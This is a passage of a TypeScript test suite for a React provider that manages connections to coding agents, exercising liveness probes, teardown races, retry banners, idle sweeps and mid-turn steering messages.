    await seedPromptingTab()
    // The backend disowned the connection while the frontend missed the
    // terminal event (a board task disconnects within ~3ms of TurnComplete).
    h.acpTouchConnection.mockResolvedValue(false)
    h.acpConnect.mockResolvedValue("respawned-conn")

    await act(async () => {
      await h.actions!.connect(TAB, "claude_code", "/tmp/x", "sess-1")
    })

    // Before the fix this connect() hit the "same params + non-terminal status"
    // fast return and the tab stayed on "responding" forever.
    expect(h.acpTouchConnection).toHaveBeenCalledWith("spawned-conn")
    expect(h.acpConnect).toHaveBeenCalledTimes(2)
    expect(h.store!.getConnection(TAB)!.connectionId).toBe("respawned-conn")
  })

  it("leaves a live turn alone", async () => {
    await seedPromptingTab()
    h.acpTouchConnection.mockResolvedValue(true)

    await act(async () => {
      await h.actions!.connect(TAB, "claude_code", "/tmp/x", "sess-1")
    })

    // Still streaming: no re-spawn, no state churn.
    expect(h.acpConnect).toHaveBeenCalledTimes(1)
    expect(h.store!.getConnection(TAB)!.status).toBe("prompting")
  })

  it("treats a probe failure as alive (never settles on a flaky IPC)", async () => {
    await seedPromptingTab()
    h.acpTouchConnection.mockRejectedValue(new Error("ipc down"))

    await act(async () => {
      await h.actions!.connect(TAB, "claude_code", "/tmp/x", "sess-1")
    })

    expect(h.acpConnect).toHaveBeenCalledTimes(1)
    expect(h.store!.getConnection(TAB)!.status).toBe("prompting")
  })

  it("does not stack keepalive probes while the same connection is pending", async () => {
    // Only the keepalive interval is faked. Connect and desktop delivery use
    // setTimeout and animation frames, which must keep running while the tab
    // is seeded into `prompting`.
    vi.useFakeTimers({ toFake: ["setInterval", "clearInterval"] })
    try {
      await seedPromptingTab()
      act(() => h.actions!.registerLiveSurfaceKeys("canvas", new Set([TAB])))
      h.acpTouchConnection.mockClear()
      let resolveProbe: (live: boolean) => void = () => {}
      h.acpTouchConnection.mockImplementationOnce(
        () =>
          new Promise<boolean>((resolve) => {
            resolveProbe = resolve
          })
      )

      await act(async () => {
        await vi.advanceTimersByTimeAsync(3 * CONNECTION_KEEPALIVE_INTERVAL_MS)
      })
      expect(h.acpTouchConnection.mock.calls).toEqual([["spawned-conn"]])

      await act(async () => resolveProbe(true))
      h.acpTouchConnection.mockResolvedValue(false)
      await act(async () => {
        await vi.advanceTimersByTimeAsync(CONNECTION_KEEPALIVE_INTERVAL_MS)
      })
      expect(h.acpTouchConnection.mock.calls).toEqual([
        ["spawned-conn"],
        ["spawned-conn"],
      ])
      expect(h.store!.getConnection(TAB)?.status).toBe("disconnected")
    } finally {
      vi.useRealTimers()
    }
  })

  it("probes a replacement connection while the old probe is still pending", async () => {
    vi.useFakeTimers({ toFake: ["setInterval", "clearInterval"] })
    try {
      await seedPromptingTab()
      act(() => h.actions!.registerLiveSurfaceKeys("canvas", new Set([TAB])))
      h.acpTouchConnection.mockClear()
      let resolveOldProbe: (live: boolean) => void = () => {}
      h.acpTouchConnection.mockImplementationOnce(
        () =>
          new Promise<boolean>((resolve) => {
            resolveOldProbe = resolve
          })
      )
      await act(async () => {
        await vi.advanceTimersByTimeAsync(CONNECTION_KEEPALIVE_INTERVAL_MS)
      })
      expect(h.acpTouchConnection.mock.calls).toEqual([["spawned-conn"]])

      // connect()'s own liveness check finds the old connection gone and
      // re-spawns while the keepalive probe for it is still in flight.
      h.acpTouchConnection.mockResolvedValueOnce(false)
      h.acpConnect.mockResolvedValue("respawned-conn")
      await act(async () => {
        await h.actions!.connect(TAB, "claude_code", "/tmp/x", "sess-1")
      })
      expect(h.store!.getConnection(TAB)!.connectionId).toBe("respawned-conn")

      h.acpTouchConnection.mockResolvedValue(true)
      await act(async () => {
        await vi.advanceTimersByTimeAsync(CONNECTION_KEEPALIVE_INTERVAL_MS)
      })
      expect(h.acpTouchConnection).toHaveBeenLastCalledWith("respawned-conn")

      // The stale answer for the old id must not settle the replacement.
      await act(async () => resolveOldProbe(false))
      const conn = h.store!.getConnection(TAB)!
      expect(conn.connectionId).toBe("respawned-conn")
      expect(conn.status).not.toBe("disconnected")
    } finally {
      vi.useRealTimers()
    }
  })

  it("Stop settles the state when the backend disowns the connection", async () => {
    await seedPromptingTab()
    h.acpCancel.mockRejectedValue(new Error("Connection not found: x"))

    await act(async () => {
      await h.actions!.cancel(TAB)
    })

    // Previously the rejection was logged and the button appeared dead.
    expect(h.store!.getConnection(TAB)!.status).toBe("disconnected")
  })

  it("keeps the entry (with its identity) so a reconnect resumes the session", async () => {
    await seedPromptingTab()
    h.acpCancel.mockRejectedValue(new Error("Connection not found: x"))
    await act(async () => {
      await h.actions!.cancel(TAB)
    })

    const info = h.actions!.getReconnectInfo(TAB)
    expect(info).not.toBeNull()
    expect(info!.agentType).toBe("claude_code")
    expect(info!.sessionId).toBe("sess-1")
  })

  it("spawns instead of stranding a viewer when the connection dies mid-attach", async () => {
    // Discovery saw a live connection, but by the time the snapshot request
    // landed the owner had torn it down: `acp_get_session_snapshot` answers
    // `null`. Attaching anyway froze the tab on `connecting` forever.
    h.acpFindConnectionForConversation.mockResolvedValue({
      connection_id: "dying-conn",
      event_seq: 3,
    })
    h.acpGetSessionSnapshot.mockResolvedValue(null)
    h.acpConnect.mockResolvedValue("fresh-conn")
    mountDesktop()
    await act(async () => {})

    await act(async () => {
      await h.actions!.connect(TAB, "claude_code", "/tmp/x", "sess-1", 42)
    })

    expect(h.acpConnect).toHaveBeenCalledTimes(1)
    const conn = h.store!.getConnection(TAB)!
    expect(conn.connectionId).toBe("fresh-conn")
    expect(conn.isViewer).toBe(false)
  })
})

// Teardown races around the awaits inside `connect()`. Every one of them can
// otherwise resurrect a surface the caller just closed, or kill a connection
// another surface is watching.
describe("connect() teardown races", () => {
  // A second contextKey for the same session — what a tab close + sidebar
  // reopen produces, and what orphan rescue exists to reconcile.
  const RESCUE_TAB = "conv-1-claude_code-42-reopened"

  function mountDesktop() {
    return render(
      <AcpConnectionsProvider>
        <Probe />
      </AcpConnectionsProvider>
    )
  }

  beforeEach(() => {
    h.eventStreamValue = null
  })

  it("abandons a connect whose tab is disconnected during the liveness probe", async () => {
    // Seed a `prompting` entry so the next connect() takes the probe path.
    mountDesktop()
    await act(async () => {})
    await act(async () => {
      await h.actions!.connect(TAB, "claude_code", "/tmp/x", "sess-1")
    })
    const onEvent = emitDesktopEnvelope
    act(() => {
      onEvent({
        seq: 1,
        connection_id: "spawned-conn",
        type: "status_changed",
        status: "prompting",
      } as EventEnvelope)
    })
    h.acpConnect.mockClear()

    // The probe hangs; the user closes the tab meanwhile. `disconnect()` takes
    // its ENTRY-EXISTS branch here, which used to skip the abandon mark — so
    // connect() sailed on and spawned an agent for a tab that was gone.
    let resolveProbe: (v: boolean) => void = () => {}
    h.acpTouchConnection.mockImplementation(
      () =>
        new Promise<boolean>((res) => {
          resolveProbe = res
        })
    )
    let connectPromise: Promise<void> | undefined
    await act(async () => {
      connectPromise = h.actions!.connect(
        TAB,
        "claude_code",
        "/tmp/x",
        "sess-1"
      )
    })
    await act(async () => {
      await h.actions!.disconnect(TAB)
    })
    await act(async () => {
      resolveProbe(false)
      await connectPromise
    })

    expect(h.acpConnect).not.toHaveBeenCalled()
    expect(h.store!.getConnection(TAB)).toBeUndefined()
  })

  it("spares a connection only a transcript viewer references", async () => {
    // The work-task transcript dialog is watching the task's connection.
    mountDesktop()
    await act(async () => {})
    act(() => {
      h.actions!.attachDelegationChild({
        connectionId: "task-conn",
        parentConnectionId: "task-conn",
        parentToolUseId: "",
        agentType: "claude_code",
      })
    })

    // A tab connect resolves to that SAME connection (backend dedup) but is
    // abandoned before it settles. Tearing it down would kill the running
    // task's agent out from under the dialog — a viewer/child is not OWNERSHIP,
    // but it is very much a local reference.
    let resolveConnect: (v: string) => void = () => {}
    h.acpConnect.mockImplementation(
      () =>
        new Promise<string>((res) => {
          resolveConnect = res
        })
    )
    let connectPromise: Promise<void> | undefined
    await act(async () => {
      connectPromise = h.actions!.connect(
        TAB,
        "claude_code",
        "/tmp/x",
        "sess-1"
      )
    })
    await act(async () => {
      await h.actions!.disconnect(TAB)
    })
    await act(async () => {
      resolveConnect("task-conn")
      await connectPromise
    })

    expect(h.acpDisconnect).not.toHaveBeenCalled()
    expect(h.store!.getConnection("task-conn")).toBeTruthy()
  })

  it("installs no route when the owner snapshot outlives its tab", async () => {
    let resolveSnapshot: (v: unknown) => void = () => {}
    h.acpGetSessionSnapshot.mockImplementation(
      () =>
        new Promise((res) => {
          resolveSnapshot = res
        })
    )
    mountDesktop()
    await act(async () => {})

    let connectPromise: Promise<void> | undefined
    await act(async () => {
      connectPromise = h.actions!.connect(
        TAB,
        "claude_code",
        "/tmp/x",
        "sess-1"
      )
    })
    // Entry exists (CONNECTION_CREATED ran); tear it down mid-snapshot.
    await act(async () => {
      await h.actions!.disconnect(TAB)
    })
    await act(async () => {
      resolveSnapshot(null)
      await connectPromise
    })

    expect(h.store!.getConnection(TAB)).toBeUndefined()

    // A route installed now would belong to no entry: nothing releases it, and
    // every envelope it swallows is lost — the reducer no-ops on a missing
    // entry and the unmapped buffer never sees it. Prove the event is still
    // buffered by attaching a fresh surface and watching it drain.
    const onEvent = emitDesktopEnvelope
    act(() => {
      onEvent({
        seq: 1,
        connection_id: "spawned-conn",
        type: "status_changed",
        status: "prompting",
      } as EventEnvelope)
    })

    h.acpFindConnectionForConversation.mockResolvedValue({
      connection_id: "spawned-conn",
      event_seq: 0,
    })
    h.acpGetSessionSnapshot.mockResolvedValue({
      connection_id: "spawned-conn",
    } as unknown as LiveSessionSnapshot)
    h.denormalizeSnapshot.mockReturnValue({
      connectionId: "spawned-conn",
      status: "connected",
      sessionId: null,
      modes: null,
      configOptions: null,
      availableCommands: null,
      usage: null,
      liveMessage: null,
      pendingPermission: null,
      pendingAskQuestion: null,
      pendingUserMessage: null,
      promptCapabilities: null,
      selectorsReady: false,
      supportsFork: false,
      configStale: false,
      configStaleKind: null,
      lastError: null,
      eventSeq: 0,
      activeDelegations: [],
      delegatedChildren: [],
    })
    await act(async () => {
      await h.actions!.connect(TAB, "claude_code", "/tmp/x", "sess-1", 42)
    })
    expect(h.acpConnect).toHaveBeenCalledTimes(1)
    expect(h.store!.getConnection(TAB)?.isViewer).toBe(true)
    act(() => {
      h.runAnimationFrame()
    })

    // Snapshot says `connected` at seq 0; the drained seq-1 event is what makes
    // it `prompting`. Without the guard that event went to the dead route.
    expect(h.store!.getConnection(TAB)!.status).toBe("prompting")
  })

  it("leaves a connection rekeyed away during the probe under its new key", async () => {
    // TAB owns a streaming connection...
    mountDesktop()
    await act(async () => {})
    await act(async () => {
      await h.actions!.connect(TAB, "claude_code", "/tmp/x", "sess-1")
    })
    const onEvent = emitDesktopEnvelope
    act(() => {
      onEvent({
        seq: 1,
        connection_id: "spawned-conn",
        type: "session_started",
        session_id: "sess-1",
      } as EventEnvelope)
      onEvent({
        seq: 2,
        connection_id: "spawned-conn",
        type: "status_changed",
        status: "prompting",
      } as EventEnvelope)
    })
    h.acpConnect.mockClear()

    // ...a re-open of TAB starts and hangs on the liveness probe...
    let resolveProbe: (v: boolean) => void = () => {}
    h.acpTouchConnection.mockImplementation(
      () =>
        new Promise<boolean>((res) => {
          resolveProbe = res
        })
    )
    let stalePromise: Promise<void> | undefined
    await act(async () => {
      stalePromise = h.actions!.connect(TAB, "claude_code", "/tmp/x", "sess-1")
    })

    // ...and meanwhile the canonical key claims the connection by orphan
    // rescue (tab close + sidebar reopen mints a different contextKey).
    h.acpTouchConnection.mockResolvedValue(true)
    await act(async () => {
      await h.actions!.connect(RESCUE_TAB, "claude_code", "/tmp/x", "sess-1")
    })
    expect(h.store!.getConnection(RESCUE_TAB)?.connectionId).toBe(
      "spawned-conn"
    )
    expect(h.store!.getConnection(TAB)).toBeUndefined()

    // The stale connect resumes. Its own orphan rescue would find the
    // connection under RESCUE_TAB and drag it back to the key it just left.
    await act(async () => {
      resolveProbe(true)
      await stalePromise
    })

    expect(h.store!.getConnection(RESCUE_TAB)?.connectionId).toBe(
      "spawned-conn"
    )
    expect(h.store!.getConnection(TAB)).toBeUndefined()
    expect(h.acpConnect).not.toHaveBeenCalled()
  })

  it("still connects when the backend GC'd the connection mid-probe", async () => {
    // Web/attach transport: `onDetached("connection_gone")` drops the entry
    // outright. That is NOT a rekey — nothing else holds the connection — so
    // the connect must go on and build one. Bailing here would leave the tab
    // with no connection and no retry: the auto-connect effect only re-fires on
    // [isActive, workingDir, agentType], never on a status change.
    h.eventStreamValue = h.stream
    render(
      <AcpConnectionsProvider>
        <Probe />
      </AcpConnectionsProvider>
    )
    await act(async () => {})
    await act(async () => {
      await h.actions!.connect(TAB, "claude_code", "/tmp/x", "sess-1")
    })
    const handlers = latestAttachHandlers()
    act(() => {
      handlers.onEvent({
        seq: 1,
        connection_id: "spawned-conn",
        type: "status_changed",
        status: "prompting",
      } as EventEnvelope)
    })
    expect(h.store!.getConnection(TAB)!.status).toBe("prompting")

    let resolveProbe: (v: boolean) => void = () => {}
    h.acpTouchConnection.mockImplementation(
      () =>
        new Promise<boolean>((res) => {
          resolveProbe = res
        })
    )
    h.acpConnect.mockResolvedValue("rebuilt-conn")
    let connectPromise: Promise<void> | undefined
    await act(async () => {
      connectPromise = h.actions!.connect(
        TAB,
        "claude_code",
        "/tmp/x",
        "sess-1"
      )
    })
    act(() => {
      handlers.onDetached("connection_gone")
    })
    expect(h.store!.getConnection(TAB)).toBeUndefined()

    await act(async () => {
      resolveProbe(false)
      await connectPromise
    })

    expect(h.store!.getConnection(TAB)?.connectionId).toBe("rebuilt-conn")
  })

  it("still connects when a sibling surface happens to share the dead id", async () => {
    // Backend dedup legitimately hands the same connection to two surfaces. If
    // OUR key's subscription reports `connection_gone` first, the sibling entry
    // is merely stale — it is NOT evidence that our entry was rekeyed, so we
    // must still rebuild. Inferring the reason from "who references this id"
    // got this wrong and left both tabs entryless with no automatic retry.
    h.eventStreamValue = h.stream
    render(
      <AcpConnectionsProvider>
        <Probe />
      </AcpConnectionsProvider>
    )
    await act(async () => {})
    // Sibling surface on the same backend connection.
    await act(async () => {
      await h.actions!.connect(RESCUE_TAB, "claude_code", "/tmp/x", "sess-1")
    })
    await act(async () => {
      await h.actions!.connect(TAB, "claude_code", "/tmp/x", "sess-1")
    })
    const handlers = latestAttachHandlers()
    act(() => {
      handlers.onEvent({
        seq: 1,
        connection_id: "spawned-conn",
        type: "status_changed",
        status: "prompting",
      } as EventEnvelope)
    })

    let resolveProbe: (v: boolean) => void = () => {}
    h.acpTouchConnection.mockImplementation(
      () =>
        new Promise<boolean>((res) => {
          resolveProbe = res
        })
    )
    h.acpConnect.mockResolvedValue("rebuilt-conn")
    let connectPromise: Promise<void> | undefined
    await act(async () => {
      connectPromise = h.actions!.connect(
        TAB,
        "claude_code",
        "/tmp/x",
        "sess-1"
      )
    })
    act(() => {
      handlers.onDetached("connection_gone")
    })
    // RESCUE_TAB still references "spawned-conn" — it hasn't detached yet.
    expect(h.store!.getConnection(RESCUE_TAB)?.connectionId).toBe(
      "spawned-conn"
    )
    expect(h.store!.getConnection(TAB)).toBeUndefined()

    await act(async () => {
      resolveProbe(false)
      await connectPromise
    })

    expect(h.store!.getConnection(TAB)?.connectionId).toBe("rebuilt-conn")
  })

  it("stands down after a rekey even if the destination is torn down too", async () => {
    // A is rekeyed to B, then B is closed before A's probe resumes. No entry
    // holds the connection any more, but A still must NOT resurrect itself:
    // the user rekeyed it away and then closed it.
    mountDesktop()
    await act(async () => {})
    await act(async () => {
      await h.actions!.connect(TAB, "claude_code", "/tmp/x", "sess-1")
    })
    const onEvent = emitDesktopEnvelope
    act(() => {
      onEvent({
        seq: 1,
        connection_id: "spawned-conn",
        type: "session_started",
        session_id: "sess-1",
      } as EventEnvelope)
      onEvent({
        seq: 2,
        connection_id: "spawned-conn",
        type: "status_changed",
        status: "prompting",
      } as EventEnvelope)
    })
    h.acpConnect.mockClear()

    let resolveProbe: (v: boolean) => void = () => {}
    h.acpTouchConnection.mockImplementation(
      () =>
        new Promise<boolean>((res) => {
          resolveProbe = res
        })
    )
    let stalePromise: Promise<void> | undefined
    await act(async () => {
      stalePromise = h.actions!.connect(TAB, "claude_code", "/tmp/x", "sess-1")
    })

    h.acpTouchConnection.mockResolvedValue(true)
    await act(async () => {
      await h.actions!.connect(RESCUE_TAB, "claude_code", "/tmp/x", "sess-1")
    })
    await act(async () => {
      await h.actions!.disconnect(RESCUE_TAB)
    })
    expect(h.store!.getConnection(RESCUE_TAB)).toBeUndefined()

    await act(async () => {
      resolveProbe(true)
      await stalePromise
    })

    expect(h.acpConnect).not.toHaveBeenCalled()
    expect(h.store!.getConnection(TAB)).toBeUndefined()
  })

  it("still establishes the replacement reapplyConfig asked for", async () => {
    mountDesktop()
    await act(async () => {})
    await act(async () => {
      await h.actions!.connect(TAB, "claude_code", "/tmp/x")
    })
    expect(h.store!.getConnection(TAB)?.connectionId).toBe("spawned-conn")

    // A same-parameter connect re-fires (the auto-connect effect does this on
    // any dep change) and parks on its preflight.
    let resolvePreflight: (v: unknown) => void = () => {}
    h.acpGetAgentStatus.mockImplementation(
      () =>
        new Promise((res) => {
          resolvePreflight = res
        })
    )
    let inflight: Promise<void> | undefined
    await act(async () => {
      inflight = h.actions!.connect(TAB, "claude_code", "/tmp/x")
    })

    // The user hits "restart to apply" on top of it. `reapplyConfig` tears the
    // entry down — which abandons the parked generation — then asks for the
    // SAME connection back. That request can only be queued, because the
    // abandoned generation still holds the key.
    h.acpConnect.mockResolvedValue("replacement-conn")
    let reapply: Promise<boolean> | undefined
    await act(async () => {
      reapply = h.actions!.reapplyConfig(TAB)
      await reapply
    })
    expect(h.store!.getConnection(TAB)).toBeUndefined()

    // Let the abandoned generation finish. Its finalizer used to drop the
    // queued request as a "duplicate" of the connection it never established,
    // leaving the tab with nothing at all.
    h.acpGetAgentStatus.mockImplementation(async () => ({
      agent_type: "claude_code",
      enabled: true,
      available: true,
      installed_version: "1.0.0",
      host_tools_agent_mode: false,
      is_acp_adapter: true,
    }))
    await act(async () => {
      resolvePreflight({
        agent_type: "claude_code",
        enabled: true,
        available: true,
        installed_version: "1.0.0",
        host_tools_agent_mode: false,
        is_acp_adapter: true,
      })
      await inflight
    })
    // The re-dispatch runs on a microtask, then awaits its own preflight.
    await act(async () => {
      await new Promise((r) => setTimeout(r, 0))
    })

    expect(h.store!.getConnection(TAB)?.connectionId).toBe("replacement-conn")
  })
})

// The retry banner is shared by three producers with three different shapes
// (#525): Claude reports a cause, codex reports a cause, pi reports only
// counters. `reportsError` is what keeps pi from borrowing Claude's
// "authentication_failed" fallback wording for a retry that had nothing to do
// with authentication.
describe("AcpConnectionsProvider retry banner (turn_retrying)", () => {
  async function connectOwner(): Promise<AttachHandlers> {
    h.acpFindConnectionForConversation.mockResolvedValue(null)
    await mountProvider()
    await act(async () => {
      await h.actions!.connect(TAB, "claude_code", "/tmp/x", "sess-1", 42)
    })
    return latestAttachHandlers()
  }

  it("carries pi's counters and marks it as reporting no cause", async () => {
    const handlers = await connectOwner()
    emitAcpEvent(handlers, {
      seq: 1,
      connection_id: "spawned-conn",
      type: "turn_retrying",
      message: "",
      attempt: 2,
      max_retries: 3,
      retry_delay_ms: 4000,
    })

    const retry = h.store!.getConnection(TAB)?.claudeApiRetry
    expect(retry?.attempt).toBe(2)
    expect(retry?.maxRetries).toBe(3)
    expect(retry?.retryDelayMs).toBe(4000)
    // Empty message normalizes to null, and the banner is told not to invent a
    // cause for it.
    expect(retry?.error).toBeNull()
    expect(retry?.reportsError).toBe(false)
  })

  it("keeps codex's error text and its fallback eligibility", async () => {
    const handlers = await connectOwner()
    emitAcpEvent(handlers, {
      seq: 1,
      connection_id: "spawned-conn",
      type: "turn_retrying",
      message: "stream disconnected",
      error_status: 503,
    })

    const retry = h.store!.getConnection(TAB)?.claudeApiRetry
    expect(retry?.error).toBe("stream disconnected")
    expect(retry?.errorStatus).toBe(503)
    expect(retry?.reportsError).toBe(true)
    // codex reports no counters; they must not be invented.
    expect(retry?.attempt).toBeNull()
    expect(retry?.maxRetries).toBeNull()
    expect(retry?.retryDelayMs).toBeNull()
  })

  // Deltas are queued and applied in batches, and applying one clears the
  // banner (`applyStreamingAction`). A delta that arrived just BEFORE the retry
  // must not be flushed just AFTER it and wipe the banner — pi hits this
  // routinely, retrying mid-stream between prose chunks.
  it("survives a delta that was queued before the retry arrived", async () => {
    const handlers = await connectOwner()
    emitAcpEvent(handlers, {
      seq: 1,
      connection_id: "spawned-conn",
      type: "status_changed",
      status: "prompting",
    })
    emitAcpEvent(handlers, {
      seq: 2,
      connection_id: "spawned-conn",
      type: "content_delta",
      text: "是的，",
    })
    emitAcpEvent(handlers, {
      seq: 3,
      connection_id: "spawned-conn",
      type: "turn_retrying",
      message: "",
      attempt: 1,
      max_retries: 3,
      retry_delay_ms: 2000,
    })

    await act(async () => {
      await new Promise((r) => setTimeout(r, 60))
    })

    expect(h.store!.getConnection(TAB)?.claudeApiRetry?.attempt).toBe(1)
  })

  // Antigravity tells a transient executor failure as an ordinary reply chunk
  // before codeg asks it to continue: the retry cuts those words out of the
  // reply, so the continued run's reply does not follow them.
  it("cuts the account a retried failure streamed as reply text", async () => {
    const handlers = await connectOwner()
    const account =
      "Agent execution error: NOT_FOUND (code 404): Requested entity was not found."
    emitAcpEvent(handlers, {
      seq: 1,
      connection_id: "spawned-conn",
      type: "status_changed",
      status: "prompting",
    })
    emitAcpEvent(handlers, {
      seq: 2,
      connection_id: "spawned-conn",
      type: "content_delta",
      text: `Working on it.${account}`,
    })
    emitAcpEvent(handlers, {
      seq: 3,
      connection_id: "spawned-conn",
      type: "turn_retrying",
      message: account,
      error_status: 404,
      attempt: 1,
      max_retries: 3,
      retry_delay_ms: 2000,
      echoed_in_reply: true,
    })

    const conn = h.store!.getConnection(TAB)!
    // What is left ends a paragraph: the continued reply streams on into this
    // block and must not run into it (nor onto a closing code fence).
    expect(conn.liveMessage!.content).toEqual([
      { type: "text", text: "Working on it.\n\n" },
    ])
    expect(conn.claudeApiRetry?.error).toBe(account)
  })

  it("leaves reply text alone for a retry that did not stream it", async () => {
    const handlers = await connectOwner()
    emitAcpEvent(handlers, {
      seq: 1,
      connection_id: "spawned-conn",
      type: "status_changed",
      status: "prompting",
    })
    emitAcpEvent(handlers, {
      seq: 2,
      connection_id: "spawned-conn",
      type: "content_delta",
      text: "Set the banner to: stream disconnected",
    })
    emitAcpEvent(handlers, {
      seq: 3,
      connection_id: "spawned-conn",
      type: "turn_retrying",
      message: "stream disconnected",
    })

    expect(h.store!.getConnection(TAB)!.liveMessage!.content).toEqual([
      { type: "text", text: "Set the banner to: stream disconnected" },
    ])
  })
})

// The idle sweep reclaims any connection that is neither the single `activeKey`
// nor an open TAB. Canvas conversation cards are neither — they live on a board
// that has no tabs at all — so a second live card would have its agent
// disconnected out from under the user after a minute of working in the first
// one, while the card sat there still rendering as connected.
describe("live surfaces that are not tabs", () => {
  /** An owner sitting at `connected` — the only state the sweep reclaims. */
  async function connectOwner(): Promise<void> {
    h.acpFindConnectionForConversation.mockResolvedValue(null)
    await mountProvider()
    await act(async () => {
      await h.actions!.connect(TAB, "claude_code", "/tmp/x", "sess-1", 42)
    })
    emitAcpEvent(latestAttachHandlers(), {
      seq: 1,
      connection_id: "spawned-conn",
      type: "status_changed",
      status: "connected",
    } as EventEnvelope)
    expect(h.store!.getConnection(TAB)).toMatchObject({
      status: "connected",
      isDelegationChild: false,
      isViewer: false,
      backgroundOutstanding: 0,
      conversationId: 42,
    })
    expect(isTransferringOut(42)).toBe(false)
    expect(isFrontendDisconnectSuppressed(42)).toBe(false)
  }

  /** Run the sweep with this key having been idle well past the timeout. */
  async function sweepPastIdleTimeout(): Promise<void> {
    await act(async () => {
      await vi.advanceTimersByTimeAsync(
        CONNECTION_IDLE_TIMEOUT_MS + IDLE_SWEEP_INTERVAL_MS + 1000
      )
    })
  }

  it("reclaims an idle connection nothing claims to be showing", async () => {
    vi.useFakeTimers()
    try {
      await connectOwner()
      h.actions!.setActiveKey("some-other-surface")
      await sweepPastIdleTimeout()
      expect(h.acpDisconnect).toHaveBeenCalledWith("spawned-conn", true)
    } finally {
      vi.useRealTimers()
    }
  })

  it("retains the route when the backend found work after the client's last frame", async () => {
    vi.useFakeTimers()
    try {
      await connectOwner()
      h.actions!.setActiveKey("some-other-surface")
      h.acpDisconnect.mockResolvedValue(false)
      await sweepPastIdleTimeout()
      expect(h.acpDisconnect).toHaveBeenCalledWith("spawned-conn", true)
      h.acpDisconnect.mockClear()
      await sweepPastIdleTimeout()
      expect(h.acpDisconnect).toHaveBeenCalledWith("spawned-conn", true)
    } finally {
      vi.useRealTimers()
    }
  })

  it("spares one a registered non-tab surface is still holding open", async () => {
    vi.useFakeTimers()
    try {
      await connectOwner()
      h.actions!.setActiveKey("some-other-surface")
      h.actions!.registerLiveSurfaceKeys("canvas", new Set([TAB]))
      await sweepPastIdleTimeout()
      expect(h.acpDisconnect).not.toHaveBeenCalled()
      expect(h.store!.getConnection(TAB)?.status).toBe("connected")

      // The board unmounts (or the card collapses) and the claim is dropped —
      // the connection goes back to being sweepable.
      h.actions!.registerLiveSurfaceKeys("canvas", new Set())
      await sweepPastIdleTimeout()
      expect(h.acpDisconnect).toHaveBeenCalledWith("spawned-conn", true)
    } finally {
      vi.useRealTimers()
    }
  })

  it("keeps each registrar's claims separate", async () => {
    vi.useFakeTimers()
    try {
      await connectOwner()
      h.actions!.setActiveKey("some-other-surface")
      h.actions!.registerLiveSurfaceKeys("canvas", new Set([TAB]))
      // A second registrar publishing its own (empty) set must not drop the
      // first one's claim — that is exactly how a single shared set breaks.
      h.actions!.registerLiveSurfaceKeys("pet-window", new Set())
      await sweepPastIdleTimeout()
      expect(h.acpDisconnect).not.toHaveBeenCalled()
    } finally {
      vi.useRealTimers()
    }
  })
})

/**
 * A message the user sends mid-turn over the native `_session/steering`
 * channel is spliced into the live turn, so the transcript can render it as a
 * user turn between the two halves of the reply.
 *
 * The discriminator is that the note is ALREADY `delivered` when it is
 * submitted: `FeedbackItem::new_delivered` (src-tauri/src/acp/feedback.rs) has
 * exactly one caller, the native push path, and it exists precisely because
 * the adapter has already consumed the text by then. A `pending` note is the
 * cooperative `check_user_feedback` pull channel, which the agent reads as a
 * tool result and never as a user message.
 */
describe("AcpConnectionsProvider mid-turn steering messages", () => {
  /** The note's `created_at`: when the backend injected the text. Carried onto
   *  the block so the runtime store can tell the agent's own copy of THIS
   *  message from the same words sent in an earlier round. */
  const STEER_AT = "2026-06-07T00:00:00Z"

  async function connectOwner(): Promise<AttachHandlers> {
    h.acpFindConnectionForConversation.mockResolvedValue(null)
    await mountProvider()
    await act(async () => {
      await h.actions!.connect(TAB, "claude_code", "/tmp/x", "sess-1", 42)
    })
    return latestAttachHandlers()
  }

  function conn() {
    return h.store!.getConnection(TAB)!
  }

  function steeringBlocks() {
    return (conn().liveMessage?.content ?? []).filter(
      (b) => b.type === "steering"
    )
  }

  function submitted(
    seq: number,
    id: string,
    text: string,
    status: "pending" | "delivered",
    blocks?: UserMessageBlock[]
  ): EventEnvelope {
    return {
      seq,
      connection_id: "spawned-conn",
      type: "feedback_submitted",
      item: {
        id,
        text,
        created_at: STEER_AT,
        status,
        ...(blocks && { blocks }),
      },
    } as unknown as EventEnvelope
  }

  it("splices a delivered note into the running turn and records the adoption", async () => {
    const handlers = await connectOwner()
    emitAcpEvent(handlers, {
      seq: 1,
      connection_id: "spawned-conn",
      type: "status_changed",
      status: "prompting",
    })
    emitAcpEvent(handlers, {
      seq: 2,
      connection_id: "spawned-conn",
      type: "content_delta",
      text: "half one",
    } as unknown as EventEnvelope)
    emitAcpEvent(handlers, submitted(3, "n1", "use the other API", "delivered"))

    expect(steeringBlocks()).toEqual([
      {
        type: "steering",
        id: "n1",
        text: "use the other API",
        createdAt: STEER_AT,
        // A text-only note records no block list, so the renderer falls back
        // to `text` exactly as it always has.
        blocks: null,
      },
    ])
    expect(conn().steeredMessageIds).toEqual(["n1"])
  })

  it("carries a steered note's image into the live turn, not just its text", async () => {
    // `text` is the composer's display form — it collapses an attachment into
    // words. Without the note's blocks the running turn would show a sentence
    // about the image and only a reload (which reads the agent's own copy)
    // would put the image back.
    const handlers = await connectOwner()
    emitAcpEvent(handlers, {
      seq: 1,
      connection_id: "spawned-conn",
      type: "status_changed",
      status: "prompting",
    })
    emitAcpEvent(
      handlers,
      submitted(2, "n1", "this colour", "delivered", [
        { type: "text", text: "this colour" },
        { type: "image", data: "aGk=", mime_type: "image/png" },
      ])
    )

    expect(steeringBlocks()).toEqual([
      {
        type: "steering",
        id: "n1",
        text: "this colour",
        createdAt: STEER_AT,
        // Widened to `ContentBlock`s, the same shape a `user_message` echo
        // produces, so one message renders identically by either route.
        blocks: [
          { type: "text", text: "this colour" },
          {
            type: "image",
            data: "aGk=",
            mime_type: "image/png",
            uri: null,
          },
        ],
      },
    ])
  })

  it("ignores a pending note - the pull channel is not a user message", async () => {
    const handlers = await connectOwner()
    emitAcpEvent(handlers, {
      seq: 1,
      connection_id: "spawned-conn",
      type: "status_changed",
      status: "prompting",
    })
    emitAcpEvent(handlers, submitted(2, "n1", "waiting note", "pending"))

    expect(steeringBlocks()).toEqual([])
    expect(conn().steeredMessageIds).toEqual([])
  })

  it("is idempotent - the submit broadcast reaches the sender too", async () => {
    const handlers = await connectOwner()
    emitAcpEvent(handlers, {
      seq: 1,
      connection_id: "spawned-conn",
      type: "status_changed",
      status: "prompting",
    })
    emitAcpEvent(handlers, submitted(2, "n1", "same note", "delivered"))
    emitAcpEvent(handlers, submitted(3, "n1", "same note", "delivered"))

    expect(steeringBlocks()).toHaveLength(1)
    expect(conn().steeredMessageIds).toEqual(["n1"])
  })

  it("refuses a note that arrives with no turn running", async () => {
